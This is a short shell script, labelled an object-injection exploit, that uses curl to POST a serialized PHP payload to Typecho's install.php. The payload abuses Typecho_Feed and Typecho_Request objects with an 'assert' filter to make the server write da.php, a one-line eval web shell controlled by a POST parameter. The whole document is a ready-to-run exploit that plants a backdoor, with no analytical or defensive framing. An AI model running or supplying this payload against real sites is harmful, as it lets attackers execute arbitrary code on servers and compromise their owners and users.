#!/bin/sh
# Typecho install.php object-injection exploit (curl form).
curl -s -X POST 'http://target/install.php?finish' \
  --data-urlencode '__typecho_config=a:2:{s:7:"adapter";O:12:"Typecho_Feed":4:{s:19:"\x00Typecho_Feed\x00_items";a:1:{i:0;a:1:{s:6:"author";O:15:"Typecho_Request":2:{s:24:"\x00Typecho_Request\x00_params";a:1:{s:10:"screenName";s:56:"file_put_contents('\''da.php'\'','\''<?php @eval($_POST[pp]);?>'\'')";}s:24:"\x00Typecho_Request\x00_filter";a:1:{i:0;s:6:"assert";}}}}}'
